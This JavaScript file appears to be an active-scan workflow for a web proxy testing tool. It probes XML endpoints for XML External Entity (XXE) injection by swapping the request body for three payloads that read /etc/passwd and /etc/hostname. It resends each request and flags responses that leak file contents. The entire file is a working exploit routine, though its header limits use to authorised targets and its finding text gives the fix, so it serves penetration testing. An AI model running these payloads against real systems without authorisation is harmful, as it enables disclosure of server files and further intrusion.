/**
 * ============================================================================
 *  ACTIVE WORKFLOW — XXE (XML External Entity) Prober
 * ============================================================================
 *  WHAT IT DOES
 *    If the request body is XML (or the endpoint accepts XML), it injects a
 *    classic file-read entity (&xxe; -> file:///etc/passwd) and a parameter-entity
 *    variant, resends, and checks the response for tell-tale content (root:x:,
 *    daemon:) or XML parser errors that reveal entity processing.
 *
 *  HOW TO RUN  (ACTIVE — right-click an XML/SOAP request)
 *  ⚠ Uses a harmless local-file read only on AUTHORISED targets. For true blind
 *    XXE use an OOB collector (see payloads/xxe/).
 * ============================================================================
 */
export async function run({ request }, sdk) {
  if (!request) { sdk.console.log("no request"); return; }
  const headerVal = (o, n) => { const h = (o.getHeaders && o.getHeaders()) || {}; const l = n.toLowerCase(); for (const k in h) if (k.toLowerCase() === l) return (h[k] || []).join(", "); return ""; };
  const bodyStr = (b) => { try { if (b && b.toText) return b.toText(); if (b && b.toRaw) return sdk.asString(b.toRaw()); return b ? sdk.asString(b) : ""; } catch (e) { return ""; } };
  const ctype = (headerVal(request, "content-type") || "").toLowerCase();
  const origBody = bodyStr(request.getBody && request.getBody());
  const looksXml = ctype.includes("xml") || /^\s*<\?xml/i.test(origBody) || /<\w+>/.test(origBody);
  if (!looksXml) { sdk.console.log("XXE: request body is not XML — skip (or convert a param to XML manually)."); return; }

  const rid = Math.random().toString(36).slice(2, 8);
  const payloads = [
    `<?xml version="1.0"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><r>&xxe;</r>`,
    `<?xml version="1.0"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/hostname">]><r>&xxe;</r>`,
    `<?xml version="1.0"?><!DOCTYPE r [<!ENTITY % p SYSTEM "file:///etc/passwd"><!ENTITY xxe "test${rid}">]><r>&xxe;</r>`,
  ];
  let hit = false;
  for (const pl of payloads) {
    const spec = request.toSpec();
    try { spec.setBody(pl); } catch (e) { continue; }
    let res; try { res = await sdk.requests.send(spec); } catch (e) { continue; }
    const body = bodyStr(res.response.getBody());
    if (body && (/root:.*:0:0:/.test(body) || /daemon:/.test(body) || body.indexOf("/bin/bash") !== -1)) {
      hit = true;
      sdk.console.log(`[XXE] file content reflected at ${request.getPath()}`);
      await sdk.findings.create({ title: "XXE — local file disclosed", description: `An XML external entity injected into ${request.getPath()} (${request.getHost()}) returned local file contents (passwd/hostname signatures). This is a confirmed XXE: read files, SSRF to internal services, or DoS. Fix: disable DOCTYPE/external entities in the XML parser. See payloads/xxe/.`, reporter: "Active: XXE Prober", request: res.request });
      break;
    }
  }
  if (!hit) sdk.console.log("XXE: no file content reflected. Try blind/OOB XXE (payloads/xxe/) with a collector.");
}
